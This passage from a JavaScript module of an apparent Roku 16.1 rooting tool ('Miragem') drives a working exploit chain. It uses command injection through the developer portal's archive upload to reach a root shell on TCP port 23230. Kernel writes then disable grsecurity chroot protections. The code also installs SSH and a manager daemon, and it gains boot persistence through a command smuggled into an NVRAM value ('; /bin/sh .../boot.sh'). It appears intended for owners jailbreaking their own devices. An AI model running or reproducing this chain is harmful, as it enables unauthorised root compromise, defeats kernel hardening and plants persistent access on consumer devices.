  if (!/^[0-9a-f]{32}$/.test(expected) || got !== expected) {
    throw new Error(t('r161ErrHelperMd5', { expected: expected || '?', got }));
  }
  return got;
}

function normalizeBytes(v) { return v instanceof Uint8Array ? v : new Uint8Array(v); }

/** Open the root_orch3 shell on TCP 23230 and run a command until marker. */
export async function rootShellExec(transport, host, command, { port = ROKU161_ROOT_PORT, timeoutMs = 12000, marker = '__MIRAGEM_161_DONE__' } = {}) {
  if (!transport || typeof transport.tcpOpen !== 'function') throw new Error(t('r161ErrNoTransport'));
  let id = null;
  try {
    id = await transport.tcpOpen({ host, port: Number(port), timeoutMs: 4000 });
    const payload = `${command}\nprintf '\\n%s\\n' '${marker}'\nexit\n`;
    await transport.tcpWrite({ id, dataBase64: bytesToBase64(utf8Encode(payload)) });
    const decoder = new TextDecoder();
    let text = '';
    const deadline = nowMs() + Math.max(1000, timeoutMs);
    while (nowMs() < deadline) {
      const r = await transport.tcpRead({ id, timeoutMs: Math.max(100, Math.min(1500, deadline - nowMs())), maxBytes: 65536 });
      const chunk = r && r.dataBase64 ? base64ToBytes(r.dataBase64) : new Uint8Array(0);
      if (chunk.length) {
        text += decoder.decode(chunk, { stream: true });
        if (text.includes(marker)) break;
      }
      if (r && r.closed && !chunk.length) break;
    }
    const idx = text.indexOf(marker);
    const output = idx >= 0 ? text.slice(0, idx) : text;
    return { ok: idx >= 0, output, raw: text, markerFound: idx >= 0 };
  } finally {
    if (id != null) { try { await transport.tcpClose({ id }); } catch { /* ignore */ } }
  }
}

async function waitRootPort(transport, host, port, timeoutMs, signal) {
  const deadline = nowMs() + Math.max(1000, timeoutMs);
  while (nowMs() < deadline) {
    if (signal && signal.aborted) throw Object.assign(new Error(t('portalErrCancelled')), { cancelled: true });
    try {
      const open = await transport.probePort({ host, port, timeoutMs: 500 });
      if (open) return true;
    } catch { /* retry */ }
    await sleep(500);
  }
  return false;
}

export const ROKU161_SUPERROOT_REQUIRED_PROBES = [
  'mount_tmpfs', 'mount_proc', 'klogctl', 'chmod', 'mknod',
  'unix_bind', 'unix_connect', 'shmget', 'shmat', 'sysctl',
];

function parseSuperrootProbes(text, probes) {
  const raw = String(text ?? '');
  const hit = (name, re) => { if (re.test(raw)) probes[name] = true; };
  hit('klogctl', /\[probe\]\s*klogctl\(READ_ALL\)\s*=\s*-?\d+\s*\(ok\)/i);
  hit('mount_tmpfs', /\[probe\]\s*mount\(tmpfs\)\s*=\s*0\s*\(ok\)/i);
  hit('mount_proc', /\[probe\]\s*mount\(proc\)\s*=\s*0\s*\(ok\)/i);
  hit('chmod', /\[probe\]\s*chmod\(0777\)\s*=\s*0\s*\(ok\)/i);
  hit('mknod', /\[probe\]\s*mknod\(c 1 3\)\s*=\s*0\s*\(ok\)/i);
  hit('unix_bind', /\[probe\]\s*unix bind\s*=\s*0\s*\(ok\)/i);
  hit('unix_connect', /\[probe\]\s*unix connect\s*=\s*0\s*\(ok\)/i);
  hit('shmget', /\[probe\]\s*shmget\s*=\s*\d+\s*\(ok\)/i);
  hit('shmat', /\[probe\]\s*shmat\s*=\s*ok/i);
  hit('klogctl', /PROBE_DMESG_RC=0\b/);
  hit('mount_tmpfs', /PROBE_MOUNT_RC=0\b/);
  hit('mount_proc', /PROBE_PROC_RC=0\b/);
  hit('chmod', /PROBE_CHMOD_RC=0\b/);
  hit('mknod', /PROBE_MKNOD_RC=0\b/);
  hit('sysctl', /PROBE_SYSCTL_RC=0\b/);
  return probes;
}

function flagAddress(target, flag) {
  const sr = target?.superroot || {};
  const flags = sr.flags || {};
  if (flag === 'grsec_lock') return String(sr.grsec_lock || '');
  const block = parseInt(String(sr.grsec_block || ''), 16);
  const off = parseInt(String(flags[flag] ?? ''), 16);
  if (!Number.isFinite(block) || !Number.isFinite(off)) return '';
  return '0x' + ((block + off) >>> 0).toString(16);
}

async function rollbackRoku161Superroot(transport, host, rootPort, target, applied, log) {
  const restored = [], failed = [];
  if (!applied.length) return { ok: true, restored, failed };
  try {
    // NUNCA usar srpatch w <addr> 1: o GhostLock tem side-effect *(value)=target-4
    // e escrever valor 1 causaria write no endereco 1 (panic/reboot). Restore seguro
    // e' via sysctl (srpatch restore le /tmp/sr_state); se grsec bloquear, reboot limpa.
    await rootShellExec(transport, host, 'cd /tmp/miragem; ./srpatch restore 2>&1; echo RC=$?', { port: rootPort, timeoutMs: 20000 });
    const flags = applied.join(' ');
    const vc = await rootShellExec(transport, host,
      `for f in ${flags}; do printf "$f="; cat /proc/sys/kernel/grsecurity/$f 2>&1; done; echo RB_DONE`,
      { port: rootPort, timeoutMs: 12000 });
    for (const flag of applied) {
      const m = new RegExp(`(?:^|[\\s#])${flag}=([0-9]+)`).exec(vc.output);
      if (m && m[1] === '1') restored.push(flag); else failed.push(flag);
    }
  } catch { for (const f of applied) failed.push(f); }
  log(t('r161LogSuperrootRollback', { restored: restored.length, failed: failed.join(',') || '0' }), failed.length ? 'warn' : 'info');
  return { ok: failed.length === 0, restored, failed, note: failed.length ? 'reboot_required' : '' };
}

/**
 * Automatic 16.1 superroot (RAM only): stages srpatch/target.env and applies
 * target.superroot.apply one flag at a time via `srpatch step <flag> --no-prim`
 * (GhostLock direct .data writes; never kread2/--dry, never sroot_tool sysctl;
 * grsec_lock stays 1). Verifies real probes and rolls back flags on failure.
 */
export async function runRoku161Superroot(transport, {
  host, rootPort = ROKU161_ROOT_PORT, target = null,
  srpatchBytes = null, staged = true,
  onLog = defaultLogger, onStage = () => {}, signal = null,
} = {}) {
  const logs = [];
  const t0 = nowMs();
  const log = (msg, level = 'info') => { const e = { t: nowMs() - t0, level, msg }; logs.push(e); try { onLog(msg, level, e); } catch { /* ignore */ } };
  const stage = (s) => { try { onStage(s); } catch { /* ignore */ } };
  const result = { ok: false, verified: false, applied: [], probes: {}, probeResults: [], sysctls: {}, lock: null, rollback: null, error: '', logs };
  let applied = [];
  try {
    if (!host) throw new Error(t('portalErrNoHost'));
    if (!target) throw new Error(t('r161ErrTargetInvalid', { reason: 'target' }));
    const sr = target.superroot || {};
    const applyRaw = Array.isArray(sr.apply) ? sr.apply.filter((x) => /^[a-z0-9_]+$/.test(String(x))) : [];
    const preferred = ['chroot_findtask', 'chroot_deny_unix', 'chroot_deny_mount', 'chroot_deny_shmat', 'chroot_deny_chroot',
      'chroot_enforce_chdir', 'chroot_deny_chmod', 'chroot_deny_mknod', 'chroot_restrict_nice', 'chroot_deny_bad_rename',
      'chroot_caps', 'chroot_deny_sysctl'];
    const apply = [...preferred.filter((x) => applyRaw.includes(x)), ...applyRaw.filter((x) => !preferred.includes(x))];
    if (!apply.length) throw new Error(t('r161ErrSuperrootMissing'));
    if (!/^0x[0-9a-fA-F]{1,8}$/.test(String(sr.grsec_block || '')) || !/^0x[0-9a-fA-F]{1,8}$/.test(String(sr.grsec_lock || ''))) {
      throw new Error(t('r161ErrSuperrootMissing'));
    }
    const srpatch = srpatchBytes ? normalizeBytes(srpatchBytes) : null;
    if (!staged && !srpatch) throw new Error(t('r161ErrSuperrootMissing'));
    stage('superroot');
    if (staged) {
      const copyCmd = 'for p in /proc/[0-9]*/root/incoming/w; do if [ -f "$p/s" ] && [ -f "$p/e" ]; then mkdir -p /tmp/miragem /tmp/appx; cp "$p/s" /tmp/miragem/srpatch && chmod 755 /tmp/miragem/srpatch && cp "$p/e" /tmp/miragem/target.env && cp "$p/e" /tmp/appx/target.env && chmod 644 /tmp/miragem/target.env /tmp/appx/target.env && echo SRPATCH_STAGED; break; fi; done';
      const cr = await rootShellExec(transport, host, copyCmd, { port: rootPort, timeoutMs: 12000 });
      if (!cr.ok || !/SRPATCH_STAGED/.test(cr.output)) {
        throw new Error(t('r161ErrSuperrootStage', { out: (cr.output || '').slice(-200) || '?' }));
      }
    } else {
      const envText = targetEnvFromTarget(target);
      const b64 = bytesToBase64(srpatch);
      const envB64 = bytesToBase64(utf8Encode(envText));
      const prep = await rootShellExec(transport, host, 'mkdir -p /tmp/miragem /tmp/appx; : > /tmp/miragem/srpatch', { port: rootPort, timeoutMs: 8000 });
      if (!prep.ok) throw new Error(t('r161ErrSuperrootStage', { out: (prep.output || '').slice(-120) || '?' }));
      for (let i = 0; i < b64.length; i += 16000) {
        const chunk = b64.slice(i, i + 16000);
        const r = await rootShellExec(transport, host, `printf '%s' '${chunk}' | busybox base64 -d >> /tmp/miragem/srpatch`, { port: rootPort, timeoutMs: 12000 });
        if (!r.ok) throw new Error(t('r161ErrSuperrootStage', { out: 'upload' }));
      }
      for (const path of ['/tmp/miragem/target.env', '/tmp/appx/target.env']) {
        const w = await rootShellExec(transport, host, `printf '%s' '${envB64}' | busybox base64 -d > ${path}`, { port: rootPort, timeoutMs: 8000 });
        if (!w.ok) throw new Error(t('r161ErrSuperrootStage', { out: 'target.env' }));
      }
      const ch = await rootShellExec(transport, host, 'chmod 755 /tmp/miragem/srpatch; chmod 644 /tmp/miragem/target.env /tmp/appx/target.env; echo SRPATCH_STAGED', { port: rootPort, timeoutMs: 8000 });
      if (!ch.ok || !/SRPATCH_STAGED/.test(ch.output)) throw new Error(t('r161ErrSuperrootStage', { out: (ch.output || '').slice(-120) || '?' }));
    }
    log(t('r161LogSuperrootStart', { count: apply.length }), 'info');
    const probes = {};
    for (const flag of apply) {
      if (signal && signal.aborted) throw Object.assign(new Error(t('portalErrCancelled')), { cancelled: true });
      const cmd = `cd /tmp/miragem; ./srpatch step ${flag} --no-prim 2>&1; rc=$?; echo RC=$rc; printf 'VAL='; cat /proc/sys/kernel/grsecurity/${flag} 2>&1`;
      let stepOk = false, lastOut = '';
      for (let attempt = 1; attempt <= 3 && !stepOk; attempt++) {
        const r = await rootShellExec(transport, host, cmd, { port: rootPort, timeoutMs: 25000 });
        lastOut = r.output || '';
        parseSuperrootProbes(lastOut, probes);
        stepOk = r.ok && new RegExp(`\\[step\\] OK:\\s*${flag}\\s*=\\s*0`).test(lastOut) && /RC=0\b/.test(lastOut) && /VAL=0\b/.test(lastOut);
        if (!stepOk && attempt < 3) await sleep(120);
      }
      log(t('r161LogSuperrootFlag', { flag, state: stepOk ? 'ok' : 'fail' }), stepOk ? 'dim' : 'warn');
      if (!stepOk) {
        result.error = t('r161ErrSuperrootStep', { flag, out: (lastOut || '').slice(-220) || '?' });
        throw new Error(result.error);
      }
      applied.push(flag);
    }
    result.applied = applied.slice();
    const pr = await rootShellExec(transport, host, 'cd /tmp/miragem; ./srpatch probe 2>&1; echo RC=$?', { port: rootPort, timeoutMs: 20000 });
    parseSuperrootProbes(pr.output, probes);
    const probeCmd = [
      'touch /tmp/probe_chmod; chmod 600 /tmp/probe_chmod; chmod 777 /tmp/probe_chmod; echo PROBE_CHMOD_RC=$?; rm -f /tmp/probe_chmod',
      'rm -f /tmp/probe_node; mknod /tmp/probe_node c 1 3; echo PROBE_MKNOD_RC=$?; rm -f /tmp/probe_node',
      'v=$(cat /proc/sys/kernel/printk); echo "$v" > /proc/sys/kernel/printk; echo PROBE_SYSCTL_RC=$?',
      'dmesg >/dev/null 2>&1; echo PROBE_DMESG_RC=$?',
      'mkdir -p /tmp/probe_mnt; mount -t tmpfs -o size=1m tmpfs /tmp/probe_mnt; a=$?; [ $a -eq 0 ] && umount /tmp/probe_mnt; echo PROBE_MOUNT_RC=$a',
      'mkdir -p /tmp/probe_proc; mount -t proc proc /tmp/probe_proc; a=$?; [ $a -eq 0 ] && umount /tmp/probe_proc; echo PROBE_PROC_RC=$a',
    ].join('; ');
    const shp = await rootShellExec(transport, host, probeCmd, { port: rootPort, timeoutMs: 20000 });
    parseSuperrootProbes(shp.output, probes);
    const verifyFlags = apply.join(' ');
    const vc = await rootShellExec(transport, host,
      `for f in ${verifyFlags}; do printf "$f="; cat /proc/sys/kernel/grsecurity/$f 2>&1; done; printf 'grsec_lock='; cat /proc/sys/kernel/grsecurity/grsec_lock 2>&1; echo RC=$?`,
      { port: rootPort, timeoutMs: 15000 });
    for (const flag of apply) {
      const m = new RegExp(`(?:^|[\\s#])${flag}=([0-9]+)`).exec(vc.output);
      result.sysctls[flag] = m ? m[1] : '';
      if (m && m[1] === '0') probes[flag] = true;
    }
    const lm = /grsec_lock=([0-9]+)/.exec(vc.output);
    result.lock = lm ? lm[1] : '';
    result.probes = probes;
    result.probeResults = ROKU161_SUPERROOT_REQUIRED_PROBES.map((name) => ({ name, ok: !!probes[name] }));
    const missingProbes = result.probeResults.filter((x) => !x.ok).map((x) => x.name);
    const flagsOk = apply.every((f) => result.sysctls[f] === '0');
    const lockOk = result.lock === '1';
    result.verified = missingProbes.length === 0 && flagsOk && lockOk;
    result.ok = result.verified;
    for (const prb of result.probeResults) log(t('r161LogSuperrootProbe', { name: prb.name, state: prb.ok ? 'ok' : 'fail' }), prb.ok ? 'dim' : 'warn');
    if (!result.verified) {
      const missing = [
        ...(missingProbes.length ? [`probes:${missingProbes.join(',')}`] : []),
        ...(!flagsOk ? [`flags:${apply.filter((f) => result.sysctls[f] !== '0').join(',')}`] : []),
        ...(!lockOk ? [`grsec_lock=${result.lock || '?'}`] : []),
      ];
      throw new Error(t('r161ErrSuperrootProbes', { missing: missing.join(' ') || '?' }));
    }
    log(t('r161LogSuperrootOk', { count: applied.length, probes: result.probeResults.filter((x) => x.ok).length }), 'ok');
    stage('superroot_done');
    return result;
  } catch (e) {
    result.error = e.message || String(e);
    if (applied.length) {
      try { result.rollback = await rollbackRoku161Superroot(transport, host, rootPort, target, applied, log); } catch { result.rollback = { ok: false, restored: [], failed: applied.slice() }; }
    }
    log(t('r161LogSuperrootFail', { err: result.error }), 'error');
    return result;
  }
}

/**
 * Run the full validated 16.1.4 chain: DCL uid33 -> root_orch3 -> root shell.
 * Returns { ok, root, rootVerified, targetVerified, output, rootPort, target, logs, error }.
 */
export async function runRoku161PortalRoot(transport, {
  host, portalPort = 80, username = 'rokudev', password = '',
  device = null, kernelsDoc = null, helperBytes = null, srpatchBytes = null,
  applySuperroot = null,
  derivedTarget = null, allowUnvalidated = false, confirmUnvalidated = false,
  onLog = defaultLogger, onStage = () => {}, signal = null,
  rootTimeoutMs = 90000, uploadRetries = 4,
} = {}) {
  const logs = [];
  const t0 = nowMs();
  const log = (msg, level = 'info') => { const e = { t: nowMs() - t0, level, msg }; logs.push(e); try { onLog(msg, level, e); } catch { /* ignore */ } };
  const stage = (s) => { try { onStage(s); } catch { /* ignore */ } };
  const result = { ok: false, root: false, rootVerified: false, targetVerified: false, target: null, rootPort: 0, output: '', logs, error: '', tempTags: [], unvalidated: false, superroot: null, superrootVerified: false };
  try {
    if (!host) throw new Error(t('portalErrNoHost'));
    const pass = password == null ? '' : String(password);
    if (!pass) throw new Error(t('digestPassRequired'));
    if (!kernelsDoc && !derivedTarget) throw new Error(t('r161ErrNoKernels'));
    let gate = matchRoku161Device(device || {}, kernelsDoc || { targets: [] });
    let target = gate.target;
    let unvalidatedTarget = false;
    if (!gate.ok) {
      if (!allowUnvalidated || !confirmUnvalidated) {
        throw new Error(t('r161ErrDeviceMismatch', { reason: gate.reason || '?' }));
      }
      let cand = derivedTarget;
      if (!cand) {
        const um = matchPortalUnvalidatedCandidate(device || {}, kernelsDoc || { targets: [] });
        if (um.ok) cand = um.target;
      }
      if (!cand) throw new Error(t('r161ErrUnvalidatedNeedsTarget'));
      const readiness = validatePortalRootTarget(cand);
      if (!readiness.ok) throw new Error(t('r161ErrTargetInvalid', { reason: [...readiness.missing, ...readiness.errors].slice(0, 6).join(', ') || 'derived' }));
      gate = matchRoku161Device(device || {}, { targets: [cand] }, { acceptUnvalidated: true });
      if (!gate.ok) throw new Error(t('r161ErrDeviceMismatch', { reason: gate.reason || '?' }));
      target = gate.target;
      unvalidatedTarget = true;
      log(t('r161LogUnvalidatedWarn', { id: target.id || '?', build: target.build || '?' }), 'warn');
    }
    result.target = target;
    result.unvalidated = unvalidatedTarget;
    verifyRoku161Helper(target, helperBytes);
    const args = roku161RootArgs(target);
    const rootPort = Number(target.root_chain.root_port) || ROKU161_ROOT_PORT;
    result.rootPort = rootPort;
    const helper = normalizeBytes(helperBytes);
    const wantSuperroot = applySuperroot === null ? !!srpatchBytes : !!applySuperroot;
    if (wantSuperroot && !srpatchBytes) throw new Error(t('r161ErrSuperrootMissing'));
    const script = utf8Encode(`#!/bin/sh\n/bin/busybox chmod 755 /cgi-bin/pkgs/p\n/cgi-bin/pkgs/p ${args.join(' ')}\n`);
    const tag = 'g' + randomDclTag(5);
    result.tempTags.push(tag);
    const zipFiles = { p: { data: helper, mode: 0o755 }, r: { data: script, mode: 0o755 } };
    if (wantSuperroot) {
      zipFiles.s = { data: normalizeBytes(srpatchBytes), mode: 0o755 };
      zipFiles.e = { data: utf8Encode(targetEnvFromTarget(target)), mode: 0o644 };
    }
    const zip = buildDclZip(zipFiles);
    const session = new PortalDclSession(transport, { host, portalPort, username, password: pass, onLog: log, signal });

    stage('portal'); log(t('r161LogTargetOk', { id: target.id, build: target.build }), 'ok');
    log(t('r161LogPortalAuth'), 'dim');
    await session.ensureChallenge();
    log(t('r161LogUploadHelper', { size: formatBytes(zip.length) }), 'info');
    await uploadDclArchive(session, zip, tag, { onLog: log, retries: uploadRetries, timeoutMs: 30000 });
    log(t('r161LogExtract'), 'info');
    await runDclCommand(session, 'busybox mkdir -p /incoming/w', { onLog: log, convertTimeoutMs: 8000, convertRetries: 2 });
    const unzip = await runDclCommand(session, `busybox unzip -o /incoming/devlib_${tag}.zip -d /incoming/w`, { onLog: log, convertTimeoutMs: 12000, convertRetries: 2 });
    if (!/inflating:\s+p\b/i.test(unzip.output) || !/inflating:\s+r\b/i.test(unzip.output) ||
        (wantSuperroot && (!/inflating:\s+s\b/i.test(unzip.output) || !/inflating:\s+e\b/i.test(unzip.output)))) {
      throw new Error(t('r161ErrExtract', { out: unzip.output.slice(0, 200) || '?' }));
    }
    const cp = await runDclCommand(session, 'busybox cp /incoming/w/p /cgi-bin/pkgs/p', { onLog: log, convertTimeoutMs: 10000, convertRetries: 2 });
    if (/No such file|error|denied/i.test(cp.output || '')) throw new Error(t('r161ErrCopy', { out: cp.output.slice(0, 200) }));
    stage('root');
    log(t('r161LogRootStart'), 'info');
    const cmd = 'busybox sh /incoming/w/r';
    const suffix = buildDclCommandSuffix(cmd);
    await uploadDclArchive(session, buildPlaceholderDclZip(), suffix, { onLog: log, retries: uploadRetries, timeoutMs: 20000 });
    const conv = await convertDclToSquash(session, { timeoutMs: Math.min(rootTimeoutMs, 65000), retries: 1, onLog: log });
    // root_orch3 may still be finishing after HTTP timeout/response; poll output + port.
    const deadline = nowMs() + rootTimeoutMs;
    let out = '';
    let portUp = false;
    while (nowMs() < deadline) {
      if (signal && signal.aborted) throw Object.assign(new Error(t('portalErrCancelled')), { cancelled: true });
      try { out = await fetchDclOut(session, { retries: 1, timeoutMs: 4000, onLog: () => {} }); } catch { /* retry */ }
      try { portUp = !!(await transport.probePort({ host, port: rootPort, timeoutMs: 600 })); } catch { portUp = false; }
      if (portUp && /ROOTSHELL_READY/i.test(out)) break;
      if (portUp && nowMs() + 1500 >= deadline) break;
      if (/ORCH3? (failed|target not found|.*patch failed)|ORCH3 kernel divergente|ORCH3 build divergente/i.test(out) && !conv.timeout) break;
      await sleep(700);
    }
    result.output = out;
    if (!portUp) throw new Error(t('r161ErrRootTimeout', { out: (out || '').slice(-240) || '?' }));
    stage('verify');
    const idRes = await rootShellExec(transport, host, 'id 2>&1', { port: rootPort, timeoutMs: 8000 });
    result.rootVerified = idRes.ok && /uid=0\(root\)|uid=0\b/.test(idRes.output);
    if (!result.rootVerified) throw new Error(t('r161ErrRootVerify', { out: (idRes.output || '').slice(0, 160) || '?' }));
    result.root = true;
    const kv = await rootShellExec(transport, host, 'cat /etc/build-info 2>&1; uname -r 2>&1; uname -a 2>&1; head -n 1 /proc/version 2>&1', { port: rootPort, timeoutMs: 8000 });
    const kvOut = kv.output || '';
    const kernelOk = kvOut.includes(target.kernel) && (!target.kernel_build || kvOut.includes(target.kernel_build));
    const buildOk = !target.build || kvOut.includes(target.build) || (!!target.build_suffix && kvOut.includes(target.build_suffix));
    result.kernelOutput = kvOut.slice(0, 480);
    result.targetVerified = kernelOk && buildOk;
    if (!kernelOk || !buildOk) throw Object.assign(new Error(t('r161ErrKernelVerify', { out: result.kernelOutput || '?' })), { root: true });
    result.ok = true;
    stage('root_done');
    log(t('r161LogRootOk', { port: rootPort, kernel: target.kernel }), 'ok');
    if (wantSuperroot) {
      const srRes = await runRoku161Superroot(transport, {
        host, rootPort, target, staged: true, onLog: log, onStage: stage, signal,
      });
      result.superroot = srRes;
      result.superrootVerified = !!srRes.verified;
      if (!srRes.ok) log(t('r161LogSuperrootFail', { err: srRes.error || '?' }), 'error');
    }
    return result;
  } catch (e) {
    result.error = e.message || String(e);
    log(t('r161LogError', { err: result.error }), 'error');
    return result;
  }
}

/** Build the manager/SSH bundle from the embedded Miragem app ZIP + this target. */
export function buildRoku161HandoffZip({ appZipBytes, target, handoffScript, extraFiles = {} } = {}) {
  if (!appZipBytes || !appZipBytes.length) throw new Error(t('r161ErrNoAppZip'));
  if (!target) throw new Error(t('r161ErrTargetInvalid', { reason: 'target' }));
  const files = unzipSync(asBytes(appZipBytes));
  const dec = new TextDecoder();
  const fin = (p) => files[p] ? normalizeBytes(files[p]) : null;
  const extra = {};
  const picks = [
    ['bin/miragemd', 'miragemd', 0o755],
    ['bin/miragem-privacy', 'miragem-privacy', 0o755],
    ['bin/mqfd', 'mqfd', 0o755],
    ['bin/ecp', 'ecp', 0o755],
    ['bin/fbserve', 'fbserve', 0o755],
    ['bin/zipapp_apply.sh', 'zipapp_apply.sh', 0o755],
    ['bin/dlna_apply.sh', 'dlna_apply.sh', 0o755],
    ['bin/apps.sh', 'apps.sh', 0o755],
    ['bin/miragem_bootstrap.sh', 'miragem_bootstrap.sh', 0o755],
    ['bin/manager.html', 'manager.html', 0o644],
    ['bin/kernels.json', 'kernels.json', 0o644],
    ['bin/store-index.json', 'store-index.json', 0o644],
    ['bin/ssh_dropbear', 'ssh_dropbear', 0o755],
    ['bin/ssh_dropbearkey', 'ssh_dropbearkey', 0o755],
    ['bin/ssh_sftp-server', 'ssh_sftp-server', 0o755],
    ['bin/ssh_scp', 'ssh_scp', 0o755],
    ['bin/ssh_cryptpw', 'ssh_cryptpw', 0o755],
    ['bin/ssh_start.sh', 'ssh_start.sh', 0o755],
    ['bin/ssh_neofetch.sh', 'ssh_neofetch.sh', 0o755],
    ['bin/ssh_shadow', 'ssh_shadow', 0o600],
  ];
  for (const [src, dst, mode] of picks) {
    const data = fin(src);
    if (data) extra[dst] = { data, mode };
    else if (dst === 'miragemd' || dst === 'manager.html') throw new Error(t('r161ErrBundleFile', { file: src }));
  }
  if (!extra['kernels.json']) extra['kernels.json'] = { data: utf8Encode(JSON.stringify({ schema: 1, updated: '', targets: [target] }, null, 2) + '\n'), mode: 0o644 };
  else {
    // Overwrite the ZIP's bin/kernels.json with the matched target copy (app zip is already current, but keep robust).
  }
  extra['target.env'] = { data: utf8Encode(targetEnvFromTarget(target)), mode: 0o644 };
  extra['target.json'] = { data: utf8Encode(JSON.stringify(target, null, 2) + '\n'), mode: 0o644 };
  if (!handoffScript) throw new Error(t('r161ErrBundleFile', { file: 'handoff.sh' }));
  extra['handoff.sh'] = { data: utf8Encode(String(handoffScript)), mode: 0o755 };
  extra['handoff.marker'] = { data: utf8Encode('miragem-roku161-handoff\n'), mode: 0o644 };
  for (const [k, v] of Object.entries(extraFiles || {})) extra[k] = v;
  return buildDclZip(extra);
}

/** Best-effort manager/SSH handoff via root shell 23230 (uses the embedded app ZIP). */
export async function runRoku161ManagerHandoff(transport, {
  host, portalPort = 80, username = 'rokudev', password = '', target,
  appZipBytes, handoffScript, rootPort = null, tempTags = [],
  onLog = defaultLogger, onStage = () => {}, signal = null, waitManagerMs = 20000, managerPort = 8090, managerProbe = null,
} = {}) {
  const logs = [];
  const log = (msg, level = 'info') => { const e = { t: nowMs(), level, msg }; logs.push(e); try { onLog(msg, level, e); } catch { /* ignore */ } };
  const result = { ok: false, managerOnline: false, sshOpen: false, status: null, tags: [], logs, error: '', output: '' };
  try {
    if (!host) throw new Error(t('portalErrNoHost'));
    const pass = password == null ? '' : String(password);
    if (!pass) throw new Error(t('digestPassRequired'));
    if (!target) throw new Error(t('r161ErrTargetInvalid', { reason: 'target' }));
    const port = Number(rootPort || target.root_chain?.root_port) || ROKU161_ROOT_PORT;
    onStage('bundle');
    log(t('r161LogHandoffBuild'), 'info');
    const zip = buildRoku161HandoffZip({ appZipBytes, target, handoffScript });
    const tag = 'm' + randomDclTag(5);
    result.tags.push(tag);
    const session = new PortalDclSession(transport, { host, portalPort, username, password: pass, onLog: log, signal });
    await session.ensureChallenge();
    await uploadDclArchive(session, zip, tag, { onLog: log, retries: 4, timeoutMs: 45000 });
    log(t('r161LogHandoffExtract', { size: formatBytes(zip.length) }), 'info');
    await runDclCommand(session, 'busybox mkdir -p /incoming/m', { onLog: log, convertTimeoutMs: 8000, convertRetries: 2 });
    const ex = await runDclCommand(session, `busybox unzip -o /incoming/devlib_${tag}.zip -d /incoming/m`, { onLog: log, convertTimeoutMs: 20000, convertRetries: 2 });
    if (!/handoff\.marker/i.test(ex.output) || !/miragemd/i.test(ex.output)) {
      throw new Error(t('r161ErrExtract', { out: ex.output.slice(0, 200) || '?' }));
    }
    onStage('handoff');
    log(t('r161LogHandoffRun'), 'info');
    const cmd = 'for p in /proc/[0-9]*/root/incoming/m; do if [ -f "$p/handoff.marker" ] && [ -f "$p/handoff.sh" ]; then /bin/sh "$p/handoff.sh" "$p"; break; fi; done';
    const hr = await rootShellExec(transport, host, cmd, { port, timeoutMs: 30000 });
    result.output = (hr.output || '').slice(0, 4000);
    if (!hr.ok) log(t('r161LogHandoffShellWarn'), 'warn');
    const deadline = nowMs() + waitManagerMs;
    while (nowMs() < deadline) {
      if (signal && signal.aborted) throw Object.assign(new Error(t('portalErrCancelled')), { cancelled: true });
      try {
        if (typeof managerProbe === 'function') {
          const st = await managerProbe();
          if (st && st.ok) { result.managerOnline = true; result.status = st.data || st; break; }
        } else {
          const open = await transport.probePort({ host, port: managerPort, timeoutMs: 600 });
          if (open) {
            const r = await httpSend(transport, { method: 'GET', url: `http://${host}:${managerPort}/api/status`, timeoutMs: 2500, headers: { Accept: 'application/json' } });
            if (r.status >= 200 && r.status < 300) {
              try { result.status = JSON.parse(responseText(r)); } catch { /* ignore */ }
              result.managerOnline = true; break;
            }
          }
        }
      } catch { /* retry */ }
      await sleep(600);
    }
    try { result.sshOpen = !!(await transport.probePort({ host, port: 22, timeoutMs: 600 })); } catch { result.sshOpen = false; }
    result.ok = result.managerOnline;
    log(result.managerOnline
      ? t('r161LogHandoffOk', { manager: result.status ? `root=${!!result.status.root}` : 'online', ssh: String(result.sshOpen) })
      : t('r161LogHandoffFail'), result.managerOnline ? 'ok' : 'warn');
    return result;
  } catch (e) {
    result.error = e.message || String(e);
    log(t('r161LogError', { err: result.error }), 'error');
    return result;
  }
}

export function extractZipEntry(zipBytes, name) {
  try {
    const files = unzipSync(asBytes(zipBytes));
    return files[name] ? normalizeBytes(files[name]) : null;
  } catch { return null; }
}

const PERSIST_HOOK = '/nvram/SharedObjectNumPages';
const PERSIST_CONTENT = '; /bin/sh /nvram/miragem/rootpersist/boot.sh';
const PERSIST_BASE = '/nvram/miragem/rootpersist';

async function uploadBytesViaRootShell(transport, host, rootPort, remotePath, data, log) {
  const b64 = bytesToBase64(normalizeBytes(data));
  const prep = await rootShellExec(transport, host, `: > ${remotePath}`, { port: rootPort, timeoutMs: 8000 });
  if (!prep.ok) throw new Error(t('r161ErrPersistStage', { out: 'prep' }));
  for (let i = 0; i < b64.length; i += 16000) {
    const chunk = b64.slice(i, i + 16000);
    const r = await rootShellExec(transport, host, `printf '%s' '${chunk}' | busybox base64 -d >> ${remotePath}`, { port: rootPort, timeoutMs: 15000 });
    if (!r.ok) throw new Error(t('r161ErrPersistStage', { out: 'upload' }));
  }
  const chk = await rootShellExec(transport, host, `md5sum ${remotePath}`, { port: rootPort, timeoutMs: 8000 });
  const want = md5(data);
  if (!chk.ok || !chk.output.includes(want)) throw new Error(t('r161ErrPersistStage', { out: `md5 ${remotePath}` }));
  log(t('r161LogPersistUploaded', { path: remotePath, size: formatBytes(data.length), md5: want.slice(0, 8) }), 'dim');
}

/**
 * Persistencia pos-boot 16.1 via hook NVRAM /nvram/SharedObjectNumPages ->
 * S20nvram_sharedobject -> boot.sh (uid=501) -> root_orch3/GhostLock -> superroot
 * -> handoff manager/SSH. A sessao root/superroot fica em RAM ate o proximo
 * boot; o hook NVRAM restaura tudo no boot via root_orch3, sem portal/senha/UAF.
 * action: enable | disable | purge | status (via root shell 23230).
 */
export async function runRoku161Persistence(transport, {
  host, rootPort = ROKU161_ROOT_PORT, target = null,
  helperBytes = null, srpatchBytes = null, appZipBytes = null, handoffScript = '',
  action = 'enable', onLog = defaultLogger,
} = {}) {
  const logs = [];
  const t0 = nowMs();
  const log = (msg, level = 'info') => { const e = { t: nowMs() - t0, level, msg }; logs.push(e); try { onLog(msg, level, e); } catch { /* ignore */ } };
  const result = { ok: false, action, enabled: false, hook: '', attempts: 0, files: 0, bundleMd5: '', output: '', error: '', logs, targetId: target?.id || '' };
  try {
    if (!host) throw new Error(t('portalErrNoHost'));
    if (action === 'disable' || action === 'purge') {
      const cmd = action === 'disable'
